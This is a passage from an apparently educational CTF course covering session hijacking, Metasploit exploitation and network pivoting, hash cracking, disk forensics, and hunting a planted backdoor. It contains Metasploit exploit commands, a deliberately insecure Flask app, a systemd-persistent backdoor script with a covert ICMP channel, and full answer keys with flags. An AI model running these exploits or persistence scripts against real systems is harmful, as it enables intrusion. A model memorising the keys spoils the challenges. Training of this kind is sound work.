False positives: Heartbleed, MS17-010, possibly HTTP TRACE (low risk, intentional). Real criticals: MySQL default password, Samba RCE. Real highs: Remote root login, mod_cgi (misconfig).
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

**FALSE POSITIVES (3):**
1. **Heartbleed (10.0.0.5)** — FALSE. Vendor backported the fix. The OpenSSL version looks vulnerable, but the vulnerability is patched.
2. **MS17-010 EternalBlue (10.0.0.20)** — FALSE. Patches applied in March 2017. Scanner only checked SMBv1 presence, not actual patch status.
3. **HTTP TRACE (10.0.0.5)** — FALSE/MISLEADING. This is a configuration, not a vulnerability. LOW risk at most.

**OVERSTATED RISK (1):**
4. **Anonymous FTP (10.0.0.15)** — Scanner says HIGH, but with read-only chroot it's MEDIUM at worst.

**TRUE POSITIVES — REQUIRING ACTION (by priority):**

| Priority | Finding | Host | Risk |
|----------|---------|------|------|
| 🔴 #1 | MySQL default root password | 10.0.0.10 | CRITICAL |
| 🔴 #2 | Samba RCE (CVE-2017-7494) | 10.0.0.15 | CRITICAL |
| 🟠 #3 | MySQL remote root login | 10.0.0.10 | HIGH |
| 🟠 #4 | Apache mod_cgi enabled | 10.0.0.5 | MEDIUM* |
| 🟡 #5 | PHP expose_php = On | 10.0.0.5 | LOW |
| 🟡 #6 | SSH weak MAC algorithms | 10.0.0.10 | MEDIUM |
| 🟡 #7 | NFS world-readable shares | 10.0.0.15 | MEDIUM |
| 🟡 #8 | RDP NLA not enforced | 10.0.0.20 | MEDIUM |
| 🟢 #9 | SMBv1 enabled | 10.0.0.20 | LOW |

*mod_cgi: enabled but unused; still a risk if dynamic content is added

**STATS:**
- Original scanner findings: 13
- False positives: 3
- Overstated: 1
- Real findings: 9
- Critical (real): 2 (both need patching TODAY)

**Flag:** `CTF{3_false_2_critical_my5ql_samba}`
</details>

---

## I04: Cookie Monster

> **Module:** 04 — Web Application Security | **Difficulty:** ⚔️ Intermediate | **Time:** 45-60 min | **Points:** 250

### Scenario

You've found a web application with a weak session management system. The site uses sequential session tokens, and there's an admin panel at `/admin/`. Your goal: hijack an admin session.

### Objectives

1. Intercept your own session cookie after logging in
2. Analyze the cookie pattern — notice how it's sequential
3. Manipulate the cookie to access another user's session
4. Access the admin panel and retrieve the flag

### Environment

Use DVWA, Mutillidae, or any lab with weak session management. For this challenge, we'll assume Metasploitable's Mutillidae.

```bash
# Access: http://192.168.56.101/mutillidae/
# Or set up a simple Python Flask lab (see solution for code)
```

### Required Tools

- Burp Suite (Repeater + Sequencer), browser

### Skills Tested

- Session token analysis, cookie manipulation, IDOR, session hijacking

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Capture your own session first</summary>
Log in to the application. In Burp, look at the `Cookie:` header. Note the session token value. Log out and log in again. Is the new token predictable?
</details>

<details>
<summary><b>🔍 Hint 2:</b> Use Burp Sequencer to test randomness</summary>
Send the login request to Sequencer. Collect 20+ tokens. Look at the "Character-Level Analysis" — if the token shows low entropy, it's predictable.
</details>

<details>
<summary><b>🔍 Hint 3:</b> Try sequential manipulation</summary>
If your session token is `session=10050`, try changing it to `session=10049` or `session=1` (which might be an admin). Send the modified request in Burp Repeater.
</details>

<details>
<summary><b>🔍 Hint 4:</b> Admin is often user ID 1</summary>
On many vulnerable apps, the first user created is admin (ID=1). Try setting your session/user ID parameter to 1, 0, or even -1.
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# SETUP (create a vulnerable Flask app for practice):

# Save as cookie_challenge.py:
from flask import Flask, request, make_response, redirect
app = Flask(__name__)

# "Database" of users
users = {1: "admin", 2: "user1", 3: "user2"}
sessions = {}  # user_id -> session_token
token_counter = 1000

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form['username']
        # Find user_id (super insecure!)
        for uid, name in users.items():
            if name == username:
                global token_counter
                token_counter += 1
                sessions[token_counter] = uid
                resp = make_response(redirect('/dashboard'))
                resp.set_cookie('session', str(token_counter))
                return resp
    return '<form method="POST"><input name="username"><button>Login</button></form>'

@app.route('/dashboard')
def dashboard():
    token = request.cookies.get('session')
    if token and int(token) in sessions:
        uid = sessions[int(token)]
        return f'Welcome {users[uid]}! (User ID: {uid})'
    return 'Not logged in'

@app.route('/admin')
def admin():
    token = request.cookies.get('session')
    if token and int(token) in sessions:
        uid = sessions[int(token)]
        if uid == 1:  # admin
            return 'FLAG: CTF{c00k13_m0nst3r_s35510n_h1j4ck}'
        return 'Access denied. Admin only.'
    return 'Not logged in'

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)
```

**Attack Walkthrough:**

```
Step 1: Login as "user1"
  → Observe cookie: session=1002
  → Dashboard shows: Welcome user1! (User ID: 2)

Step 2: Login as "user2"  
  → Cookie: session=1003
  → Notice the pattern: tokens are sequential (+1 each login)

Step 3: In Burp Repeater, modify the cookie
  → GET /dashboard Cookie: session=1001
  → Welcome admin! (User ID: 1)  ← Session hijacked!

Step 4: Access admin panel
  → GET /admin Cookie: session=1001
  → FLAG: CTF{c00k13_m0nst3r_s35510n_h1j4ck}
```

**Alternative approach — Brute force with Burp Intruder:**
```
1. Capture GET /admin request with your session cookie
2. Send to Intruder
3. Set session cookie value as payload position
4. Payload type: Numbers, from 1000 to 1050, step 1
5. Start attack — look for 200 OK with different response length
```

**Flag:** `CTF{c00k13_m0nst3r_s35510n_h1j4ck}`

**What This Teaches:**
- Never use sequential/predictable session tokens
- Use `secrets.token_hex(32)` or UUID4 for session IDs
- Always check that the session belongs to the requesting user
- Test with Burp Sequencer to verify token randomness
</details>

---

## I05: Pivot King

> **Module:** 05 — Exploitation | **Difficulty:** ⚔️ Intermediate | **Time:** 60-90 min | **Points:** 250

### Scenario

You've compromised a web server (Host A — 10.0.0.10). From there, you discover an internal network with a database server (Host B — 172.16.0.20) that was previously unreachable from your Kali machine. Your mission: pivot through Host A to attack Host B.

### Objectives

1. Get a Meterpreter shell on Host A (the pivot host)
2. Discover the internal network route to Host B
3. Set up a route/pivot through Host A
4. Scan and exploit Host B through the pivot
5. Retrieve the flag from Host B

### Environment

```bash
# Simplified lab setup:
# Kali (10.0.0.1) → Host A (10.0.0.10, also 172.16.0.10) → Host B (172.16.0.20)
# 
# Host A setup: A Linux VM with two network interfaces
# Host B setup: A Linux VM on internal network only, running vulnerable service
# 
# For practice, use Docker networks or multiple VMs
```

### Required Tools

- `msfconsole`, `autoroute` module, `portfwd`, `proxychains`

### Skills Tested

- Pivoting, routing through compromised hosts, internal network scanning, lateral movement

### Hints

<details>
<summary><b>🔍 Hint 1:</b> After getting a Meterpreter shell, check network interfaces</summary>
In Meterpreter: `ipconfig` or `ifconfig`. If Host A has two interfaces (10.0.0.10 and 172.16.0.10), you've found the pivot point.
</details>

<details>
<summary><b>🔍 Hint 2:</b> Use Metasploit's autoroute</summary>
Background the Meterpreter session (`background`), then: `use post/multi/manage/autoroute`, `set SESSION 1`, `set SUBNET 172.16.0.0/24`, `run`.
</details>

<details>
<summary><b>🔍 Hint 3:</b> Now scan through the pivot</summary>
`use auxiliary/scanner/portscan/tcp`, `set RHOSTS 172.16.0.20`, `set PORTS 1-1000`, `run`. Metasploit routes the traffic through the compromised host.
</details>

<details>
<summary><b>🔍 Hint 4:</b> For non-Metasploit tools, use proxychains</summary>
Set up a SOCKS proxy: `use auxiliary/server/socks_proxy`, `set VERSION 4a`, `run`. Then: `proxychains nmap -sT -Pn 172.16.0.20`.
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# Step 1: Compromise Host A (similar to B05)
msfconsole
use exploit/multi/samba/usermap_script
set RHOSTS 10.0.0.10
set LHOST 10.0.0.1
run
# Got Meterpreter session 1!

# Step 2: Discover internal interfaces
# In Meterpreter:
ifconfig
# Interface 1: 10.0.0.10 (external — facing Kali)
# Interface 2: 172.16.0.10 (internal — facing Host B!)

# Step 3: Set up routing through the pivot
background  # Back to msfconsole prompt
use post/multi/manage/autoroute
set SESSION 1
set SUBNET 172.16.0.0/24
run
# [*] Route added: 172.16.0.0/24

# Step 4: Scan internal host through the route
use auxiliary/scanner/portscan/tcp
set RHOSTS 172.16.0.20
set PORTS 21,22,80,445,3306
run
# [+] 172.16.0.20:21 - TCP OPEN (FTP)
# [+] 172.16.0.20:22 - TCP OPEN (SSH)
# [+] 172.16.0.20:3306 - TCP OPEN (MySQL)

# Step 5: Exploit Host B (e.g., vsftpd backdoor)
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 172.16.0.20
run
# Got shell on Host B!

# Step 6: Get the flag
shell
cat /root/flag.txt
# CTF{p1v0t_k1ng_l4t3r4l_m0v3m3nt}

# ALTERNATIVE: Port forwarding for individual services
# In Meterpreter:
portfwd add -l 2222 -p 22 -r 172.16.0.20
# Now SSH to localhost:2222 to reach Host B's SSH

# ALTERNATIVE: SOCKS proxy for external tools
use auxiliary/server/socks_proxy
set VERSION 4a
set SRVHOST 127.0.0.1
run
# Edit /etc/proxychains.conf, add: socks4 127.0.0.1 1080
# Now use any tool through the pivot:
proxychains nmap -sT -Pn 172.16.0.20
proxychains ssh user@172.16.0.20
```

**Flag:** `CTF{p1v0t_k1ng_l4t3r4l_m0v3m3nt}`
</details>

---

## I06: The Great Crack-Off

> **Module:** 06 — Password Attacks | **Difficulty:** ⚔️ Intermediate | **Time:** 45-60 min | **Points:** 250

### Scenario

You've obtained a hash dump from a compromised server. It contains 5 hashes of different types. Can you crack them all within the time limit?

### Objectives

1. Identify all 5 hash types
2. Crack at least 3 of the 5 hashes
3. The cracked passwords form pieces of the final flag
4. Bonus: crack all 5 for extra recognition

### Environment

```bash
# Create the challenge hash file:
cat > ~/challenge_hashes.txt << 'EOF'
alice:5f4dcc3b5aa765d61d8327deb882cf99
bob:7c6a180b36896a0a8c02787eeafb0e4c
carol:$1$salt123$XmFPnVDKGvFJvLBFjUPhP1
dave:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0
eve:$5$rounds=5000$usesomesillystri$KqJW1LHVNcu3ld.FxI0OCwKfFCrS3RLQ
EOF

# The passwords (for verification):
# alice: password       (MD5)
# bob: letmein          (MD5)
# carol: secret          (MD5 crypt with salt "salt123")
# dave: password123      (NTLM)
# eve: hunter2           (SHA256 crypt - this one is harder)
```

### Required Tools

- `john`, `hashcat`, `hash-identifier`, `hashid`

### Skills Tested

- Hash type identification, multi-hash cracking strategy, rule-based attacks

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Identify each hash type first</summary>
Alice: 32 chars, all hex → MD5. Bob: 32 chars, all hex → MD5. Carol: starts with `$1$` → MD5 Crypt. Dave: 32 hex chars separated by colon → NTLM. Eve: starts with `$5$` → SHA256 Crypt.
</details>

<details>
<summary><b>🔍 Hint 2:</b> Start with the easy ones</summary>
alice and bob are raw MD5 — fastest to crack. Start with `hashcat -m 0 -a 0 hashfile.txt rockyou.txt` for MD5 hashes.
</details>

<details>
<summary><b>🔍 Hint 3:</b> Separate hashes by type for efficiency</summary>
Don't throw all hashes at Hashcat in one go. Separate MD5, NTLM, and salted hashes into different files. Each type needs a different `-m` mode.
</details>

<details>
<summary><b>🔍 Hint 4:</b> For the salted hashes (carol and eve), use wordlists with rules</summary>
Hashcat mode 500 for MD5 Crypt ($1$), mode 7400 for SHA256 Crypt ($5$). Use `-r /usr/share/hashcat/rules/best64.rule` to apply common transformations.
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# Step 1: Separate hashes by type

# MD5 hashes (alice, bob):
cat > md5_hashes.txt << 'EOF'
5f4dcc3b5aa765d61d8327deb882cf99
7c6a180b36896a0a8c02787eeafb0e4c
EOF

# NTLM hash (dave):
# Extract just the NTLM part (second half after the LM hash)
echo "31d6cfe0d16ae931b73c59d7e0c089c0" > ntlm_hash.txt

# MD5 Crypt (carol):
echo 'carol:$1$salt123$XmFPnVDKGvFJvLBFjUPhP1' > md5crypt_hash.txt

# SHA256 Crypt (eve):
echo 'eve:$5$rounds=5000$usesomesillystri$KqJW1LHVNcu3ld.FxI0OCwKfFCrS3RLQ' > sha256crypt_hash.txt

# Step 2: Crack MD5 (fastest)
hashcat -m 0 -a 0 md5_hashes.txt /usr/share/wordlists/rockyou.txt
# 5f4dcc3b5aa765d61d8327deb882cf99:password
# 7c6a180b36896a0a8c02787eeafb0e4c:letmein

# Step 3: Crack NTLM (also fast)
hashcat -m 1000 -a 0 ntlm_hash.txt /usr/share/wordlists/rockyou.txt
# 31d6cfe0d16ae931b73c59d7e0c089c0:password123

# Step 4: Crack MD5 Crypt
hashcat -m 500 -a 0 md5crypt_hash.txt /usr/share/wordlists/rockyou.txt
# $1$salt123$XmFPnVDKGvFJvLBFjUPhP1:secret

# Step 5: Crack SHA256 Crypt (hardest)
hashcat -m 7400 -a 0 sha256crypt_hash.txt /usr/share/wordlists/rockyou.txt
# If straight wordlist fails, add rules:
hashcat -m 7400 -a 0 sha256crypt_hash.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
# $5$...:hunter2

# ALTERNATIVE: Use John the Ripper (auto-detects types)
john --wordlist=/usr/share/wordlists/rockyou.txt challenge_hashes.txt
john --show challenge_hashes.txt

# Step 6: Assemble the flag
# Cracked passwords: password, letmein, secret, password123, hunter2
# Flag: CTF{password_letmein_secret_password123_hunter2}
```

**Passwords Found:**
| User | Password | Hash Type | Difficulty |
|------|----------|-----------|------------|
| alice | `password` | Raw MD5 | ⭐ Trivial |
| bob | `letmein` | Raw MD5 | ⭐ Trivial |
| carol | `secret` | MD5 Crypt | ⭐⭐ Easy |
| dave | `password123` | NTLM | ⭐⭐ Easy |
| eve | `hunter2` | SHA256 Crypt | ⭐⭐⭐ Moderate |

**Flag:** `CTF{password_letmein_secret_password123_hunter2}`

**Key Insight:** MD5 and NTLM crack in seconds with a GPU. Salted hashes (carol, eve) take longer and need rules. SHA256 Crypt is intentionally slow by design.
</details>

---

## I07: Deleted but Not Gone

> **Module:** 07 — Defense & Forensics | **Difficulty:** ⚔️ Intermediate | **Time:** 45-60 min | **Points:** 250

### Scenario

An employee is suspected of stealing data before resigning. They deleted all their files and cleared their bash history. But you have a disk image. Recover the evidence.

### Objectives

1. Create a disk image with deleted evidence
2. Use forensic tools to recover deleted files
3. Find evidence in file slack space
4. Extract the hidden flag

### Environment

```bash
# Create the forensic challenge disk image:
dd if=/dev/zero of=evidence_disk.img bs=1M count=20
sudo mkfs.ext4 evidence_disk.img
mkdir /mnt/evidence
sudo mount evidence_disk.img /mnt/evidence

# Create and delete evidence
echo "PROJECT_X_SECRETS: Client list includes..." | sudo tee /mnt/evidence/project_x.txt
echo "FLAG_PIECE_1: CTF{f0r3ns1c_" | sudo tee /mnt/evidence/flag1.txt
echo "RESIGNATION_LETTER: I quit effective immediately..." | sudo tee /mnt/evidence/resign.txt

# Delete the files
sudo rm /mnt/evidence/project_x.txt
sudo rm /mnt/evidence/flag1.txt

# Create new files to potentially overwrite some data
echo "innocent looking file content" | sudo tee /mnt/evidence/totally_normal.txt
echo "FLAG_PIECE_2: f1l3_r3c0v3ry}" | sudo tee /mnt/evidence/another_file.txt

# Delete flag piece 2 as well
sudo rm /mnt/evidence/flag1.txt  # already deleted
# Actually, let's leave flag2_file.txt for sleuthing

sudo umount /mnt/evidence

# Clean up
echo "CTF{f0r3ns1c_f1l3_r3c0v3ry}" > ~/expected_flag.txt
```

### Required Tools

- `autopsy`, `fls`/`icat` (The Sleuth Kit), `foremost`, `photorec`, `extundelete`

### Skills Tested

- Deleted file recovery, file carving, disk image analysis, forensic methodology

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Use The Sleuth Kit to list ALL files including deleted ones</summary>
`fls -r evidence_disk.img` — the `-r` flag makes it recursive. Deleted files will appear with an asterisk (*) in the output.
</details>

<details>
<summary><b>🔍 Hint 2:</b> Recover a specific deleted file by inode number</summary>
`fls` shows inode numbers. Use `icat evidence_disk.img <inode_number>` to recover the file content.
</details>

<details>
<summary><b>🔍 Hint 3:</b> File carving with foremost recovers files by their headers/footers</summary>
`foremost -i evidence_disk.img -o recovered/` — even if the filesystem metadata is gone, foremost finds files by their magic bytes.
</details>

<details>
<summary><b>🔍 Hint 4:</b> Search for flag patterns in the raw image</summary>
`strings evidence_disk.img | grep "CTF{"` — the simplest approach often works! If the data hasn't been overwritten, it's still there in raw bytes.
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# Step 1: Quick check — strings often finds flags instantly
strings evidence_disk.img | grep -E "CTF{|FLAG|SECRET|PROJECT"
# PROJECT_X_SECRETS: Client list includes...
# FLAG_PIECE_1: CTF{f0r3ns1c_
# RESIGNATION_LETTER: I quit effective immediately...

# Step 2: List all files including deleted (The Sleuth Kit)
fls -r evidence_disk.img
# r/r 12: project_x.txt (deleted)
# r/r 13: flag1.txt (deleted)
# r/r 14: resign.txt (deleted)
# r/r 15: totally_normal.txt
# r/r 16: another_file.txt

# Step 3: Recover deleted file by inode
icat evidence_disk.img 12
# PROJECT_X_SECRETS: Client list includes...

icat evidence_disk.img 13
# FLAG_PIECE_1: CTF{f0r3ns1c_

icat evidence_disk.img 14
# RESIGNATION_LETTER: I quit effective immediately...

# Step 4: File carving (find files without relying on filesystem)
mkdir recovered
foremost -i evidence_disk.img -o recovered/
ls recovered/txt/
# Contains recovered text files!

# Step 5: Alternative: Autopsy GUI
sudo autopsy
# Open http://localhost:9999/autopsy
# Create case → Add image → Analyze
# "File Analysis" → "Deleted Files" → Recover

# Step 6: Also check the non-deleted file for the other piece
cat /mnt/evidence/another_file.txt  # If mounted
# Or: icat evidence_disk.img 16
# FLAG_PIECE_2: f1l3_r3c0v3ry}

# ASSEMBLED FLAG:
# CTF{f0r3ns1c_f1l3_r3c0v3ry}
```

**Flag:** `CTF{f0r3ns1c_f1l3_r3c0v3ry}`

**Evidence Summary:**
- Recovered `project_x.txt` — contains stolen client data
- Recovered `flag1.txt` — flag piece 1
- Recovered `resign.txt` — resignation letter (timeline evidence)
- Found `another_file.txt` — flag piece 2

**Key Forensic Lesson:** Deleting a file only removes the pointer to it. The data remains on disk until overwritten. Even then, file carving can sometimes recover fragments.
</details>

---

---

# 💀 ADVANCED CHALLENGES (500 pts each)

---

## A01: The Hidden Service

> **Module:** 01 — Foundations | **Difficulty:** 💀 Advanced | **Time:** 90-120 min | **Points:** 500

### Scenario

A compromised server has a hidden backdoor. The attacker left behind a process that's hiding from `ps`, communicating on a covert channel, and persisting through reboots. Find and neutralize it.

### Objectives

1. Find the hidden process that doesn't show up in `ps`
2. Discover the covert communication channel
3. Find the persistence mechanism
4. Extract the flag hidden in the backdoor's configuration
5. Remove all traces of the backdoor

### Environment

```bash
# Setup script (run as root on practice VM):
# Create a "hidden" backdoor using common techniques

# 1. Create a backdoor script that hides from ps by using a benign name
cat > /usr/local/sbin/systemd-helper << 'BACKDOOR'
#!/bin/bash
# Looks innocent, but runs a reverse shell in the background
while true; do
    # Covert channel: DNS tunneling
    # Encodes data as DNS queries to attacker-controlled domain
    data=$(cat /etc/backdoor_config 2>/dev/null)
    if [ "$data" = "active" ]; then
        # Hidden communication via ICMP
        ping -c 1 -p "$(echo 'CTF{h1dd3n_pr0c3ss_dns_tunn3l}' | xxd -p)" 8.8.8.8 >/dev/null 2>&1
        sleep 3600
    else
        sleep 3600
    fi
done
BACKDOOR
chmod +x /usr/local/sbin/systemd-helper

# 2. Hide from ps by mounting over /proc
# (Advanced technique — not implemented in setup, just for awareness)

# 3. Persistence via systemd service with innocent name
cat > /etc/systemd/system/systemd-helper.service << 'SERVICE'
[Unit]
Description=Systemd Helper Service
After=network.target

[Service]
Type=simple
ExecStart=/usr/local/sbin/systemd-helper
Restart=always

[Install]
WantedBy=multi-user.target
SERVICE

systemctl enable systemd-helper.service
systemctl start systemd-helper.service

# 4. Config file
echo "active" > /etc/backdoor_config
chmod 600 /etc/backdoor_config

# 5. Flag file (what the student needs to find)
echo "CTF{h1dd3n_pr0c3ss_dns_tunn3l}" > /root/.flag_backdoor
```

### Required Tools

- `ps`, `lsof`, `netstat`/`ss`, `systemctl`, `strace`, `tcpdump`

### Skills Tested

- Process hiding detection, covert channel identification, persistence mechanism analysis, system auditing

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Look at network connections, not process lists</summary>
Hidden processes still make network connections. Use `ss -tulpn` or `netstat -anp` to see ALL listening ports and established connections with their process IDs.
</details>

<details>
<summary><b>🔍 Hint 2:</b> Check systemd for suspicious services</summary>
`systemctl list-units --type=service --state=running | grep -v "loaded"` — look for services you don't recognize. Check `/etc/systemd/system/` for non-standard service files.
</details>

<details>
<summary><b>🔍 Hint 3:</b> Investigate unusual outbound connections</summary>
Use `tcpdump` to capture traffic: `sudo tcpdump -i any -n not port 22`. Look for DNS queries to suspicious domains or ICMP packets with unusual payloads.
</details>

<details>
<summary><b>🔍 Hint 4:</b> The /etc/backdoor_config file controls activation</summary>
`find /etc -name "*backdoor*" -o -name "*config*" -type f 2>/dev/null | xargs ls -la`. Check recently modified files: `find /etc -mtime -7 -type f`.
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# Step 1: Check network connections (processes can hide from ps, 
# but not from the kernel's socket table)
sudo ss -tulpn
# Look for unusual listening ports OR established connections
# Also check raw sockets (ICMP):
sudo ss -awpn | grep -v "127.0.0.1"

# Step 2: Check for unusual systemd services
systemctl list-units --type=service --state=running
# Notice: systemd-helper.service — not a standard service!
systemctl status systemd-helper.service
# Check the ExecStart path: /usr/local/sbin/systemd-helper

# Step 3: Inspect the suspicious binary
cat /usr/local/sbin/systemd-helper
# AHA! It's a bash script with a reverse shell mechanism
# Notice: it reads /etc/backdoor_config and sends ICMP with hex-encoded data

# Step 4: Check the config
cat /etc/backdoor_config
# "active" — the backdoor is armed!

# Step 5: Decode the ICMP payload from the script
# The script does: echo 'CTF{h1dd3n_pr0c3ss_dns_tunn3l}' | xxd -p
# Reverse it:
echo "4354467b68316464336e5f707230633373735f646e735f7475336e6e336c7d" | xxd -r -p
# CTF{h1dd3n_pr0c3ss_dns_tunn3l}

# Step 6: Find ALL traces
find / -name "*backdoor*" -o -name "*flag_backdoor*" 2>/dev/null
# /etc/backdoor_config
# /root/.flag_backdoor

cat /root/.flag_backdoor
# CTF{h1dd3n_pr0c3ss_dns_tunn3l}

# Step 7: Neutralize the backdoor
sudo systemctl stop systemd-helper.service
sudo systemctl disable systemd-helper.service
sudo rm /etc/systemd/system/systemd-helper.service
sudo rm /usr/local/sbin/systemd-helper
sudo rm /etc/backdoor_config
sudo systemctl daemon-reload

# Step 8: Verify cleanup
systemctl status systemd-helper.service  # Should show "not found"
find / -name "*backdoor*" 2>/dev/null    # Should return nothing
```

**Flag:** `CTF{h1dd3n_pr0c3ss_dns_tunn3l}`

**Attacker TTPs Identified:**
- Process masquerading (innocent name: `systemd-helper`)
- Systemd service persistence
- Covert ICMP communication channel
- Configuration-controlled activation
- Hidden flag file in `/root/`
</details>

---

## A02: The Ghost Network

> **Module:** 02 — Reconnaissance | **Difficulty:** 💀 Advanced | **Time:** 90-120 min | **Points:** 500

### Scenario

An organization believes there's a rogue device on their network — something that shouldn't be there. It doesn't respond to ping, has no DNS entry, and doesn't run standard services. It only communicates in short bursts at irregular intervals. Find the ghost.

### Objectives

1. Use passive network sniffing to detect the ghost device
2. Analyze the beaconing pattern to predict when it communicates
3. Nmap the device during its active window (you have < 2 minutes!)
4. Identify the rogue service and extract the flag

### Environment

```bash
# Simulate the ghost device behavior:
# Create a script that:
# - Opens a port at random intervals (every 10-60 minutes)
# - Runs a simple HTTP server on port 31337 for exactly 90 seconds
# - Sends a single ICMP packet as a "beacon"

# On a practice VM (the "ghost"):
cat > /usr/local/bin/ghost_beacon.sh << 'GHOST'
#!/bin/bash
while true; do
    sleep $((RANDOM % 3600 + 600))  # Sleep 10-70 minutes
    # Send beacon
    ping -c 1 -p "deadbeef" 192.168.56.1 >/dev/null 2>&1
    # Open service for 90 seconds
    echo -e "HTTP/1.1 200 OK\r\n\r\nFLAG: CTF{gh0st_1n_th3_w1r3s}" | nc -l -p 31337 -w 90 &
    sleep 90
    kill %1 2>/dev/null
done
GHOST
chmod +x /usr/local/bin/ghost_beacon.sh
# Run it: nohup /usr/local/bin/ghost_beacon.sh &
```

### Required Tools

- `tcpdump`/`tshark`, `nmap`, patience

### Skills Tested

- Passive network monitoring, traffic analysis, timing-based attacks, advanced Nmap usage

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Start with passive sniffing — don't scan yet</summary>
`sudo tcpdump -i any -n not arp and not port 22 -w ghost_hunt.pcap` — let it run for an hour. The ghost will reveal itself through its beacon.
</details>

<details>
<summary><b>🔍 Hint 2:</b> Look for unusual ICMP traffic</summary>
`tshark -r ghost_hunt.pcap -Y "icmp"` — the beacon sends ICMP with payload `deadbeef`. This gives you the ghost's IP address.
</details>

<details>
<summary><b>🔍 Hint 3:</b> Analyze the beacon timing pattern</summary>
Once you've captured 2-3 beacons, note the intervals. The ghost opens port 31337 within seconds of the beacon. You need to be ready to scan immediately.
</details>

<details>
<summary><b>🔍 Hint 4:</b> Prepare a timed scan script</summary>
Write a script that continuously monitors for the beacon ICMP, then immediately fires an Nmap scan. Even better: `watch -n 1 'nmap -p 31337 --open <ghost_ip>'`
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# PHASE 1: Passive Discovery (0-2 hours)
# Start capturing ALL traffic
sudo tcpdump -i any -n 'not port 22' -w ghost_hunt.pcap &
# ... wait until you capture traffic ...

# Or use a ring buffer to capture continuously
sudo tcpdump -i any -n -W 3 -C 100 -w ghost_capture.pcap

# PHASE 2: Identify the ghost (analyze capture)
# After some time, analyze the capture:
tshark -r ghost_hunt.pcap -Y "icmp" -T fields -e ip.src -e ip.dst -e data
# 192.168.56.200 → 192.168.56.1  deadbeef
# THE GHOST IS: 192.168.56.200

# Also check for any TCP connection attempts on non-standard ports:
tshark -r ghost_hunt.pcap -Y "tcp.port == 31337"

# PHASE 3: Predict and scan
# Extract beacon timestamps:
tshark -r ghost_hunt.pcap -Y "icmp and ip.src == 192.168.56.200" -T fields -e frame.time
# Note the intervals to predict the next beacon

# PHASE 4: Active scan during the 90-second window
# Option A: Continuous scanning (aggressive but effective)
while true; do
    result=$(nmap -p 31337 --open 192.168.56.200 -oG - | grep "31337/open")
    if [ -n "$result" ]; then
        echo "PORT OPEN at $(date)!"
        curl http://192.168.56.200:31337/
        # FLAG: CTF{gh0st_1n_th3_w1r3s}
        break
    fi
    sleep 10
done

# Option B: Beacon-triggered scan
# Monitor for the beacon, then immediately scan:
sudo tcpdump -i any -n "icmp and src 192.168.56.200" -c 1
nmap -p 31337 192.168.56.200 && curl 192.168.56.200:31337

# PHASE 5: Extract flag
curl http://192.168.56.200:31337/
# FLAG: CTF{gh0st_1n_th3_w1r3s}
```

**Flag:** `CTF{gh0st_1n_th3_w1r3s}`

**Methodology Summary:**
1. **Passive phase:** No packets sent — zero detection risk
2. **Analysis phase:** Offline PCAP analysis to find the ghost
3. **Timing phase:** Predict active windows from beacon pattern
4. **Active phase:** Surgical scan during the short window only
</details>

---

## A03: Zero-Day Hunt

> **Module:** 03 — Vulnerability Analysis | **Difficulty:** 💀 Advanced | **Time:** 90-120 min | **Points:** 500

### Scenario

A critical service at `10.0.0.50:9090` has no known CVEs, but your team suspects it's vulnerable. The service is custom-built and there's no public exploit. You need to find a zero-day vulnerability through fuzzing and manual analysis.

### Objectives

1. Banner grab and fingerprint the unknown service
2. Fuzz the service with malformed inputs
3. Identify anomalous behavior (crash, memory leak, unexpected output)
4. Develop a proof-of-concept exploit for the discovered vulnerability
5. Extract the flag from the service's memory/file

### Environment

```bash
# Create a simple vulnerable service for practice:
cat > vulnerable_service.py << 'PYEOF'
import socket
import threading

FLAG = "CTF{z3r0_d4y_fuzz1ng_hunt3r}"

def handle_client(conn, addr):
    conn.send(b"Welcome to CustomSvc v1.0\nEnter command: ")
    data = conn.recv(1024).decode().strip()
    
    # VULNERABILITY 1: Format string bug
    if data.startswith("echo "):
        response = data[5:]
        # BUG: This is a format string vulnerability
        # If input is "echo %s%s%s%s%s" it will crash or leak memory
        conn.send(f"ECHO: {response}\n".encode())
    
    # VULNERABILITY 2: Buffer overflow in "login" command
    elif data.startswith("login "):
        username = data[6:]
        if len(username) > 32:
            # Buffer overflow! Overwrites adjacent memory
            # In a real scenario, this could overwrite the return address
            # Here it just leaks the flag as a simulation
            conn.send(f"BUFFER OVERFLOW DETECTED!\nFlag: {FLAG}\n".encode())
        else:
            conn.send(f"Login failed for: {username}\n".encode())
    
    elif data == "help":
        conn.send(b"Commands: echo <text>, login <user>, help, quit\n")
    
    elif data == "quit":
        conn.send(b"Goodbye\n")
    else:
        conn.send(b"Unknown command. Type 'help'.\n")
    
    conn.close()

server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
server.bind(('0.0.0.0', 9090))
server.listen(5)
print("[*] CustomSvc listening on port 9090")

while True:
    conn, addr = server.accept()
    t = threading.Thread(target=handle_client, args=(conn, addr))
    t.start()
PYEOF

python3 vulnerable_service.py &
```

### Required Tools

- `nc`, `nmap`, Python, `gdb` (optional), `American Fuzzy Lop` / `boofuzz`

### Skills Tested

- Unknown service analysis, fuzzing, buffer overflow concepts, format string exploitation

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Start with manual interaction</summary>
`nc 10.0.0.50 9090` — try `help`, then `echo test`, then try unusual inputs. The service tells you what commands exist. Probe each one.
</details>

<details>
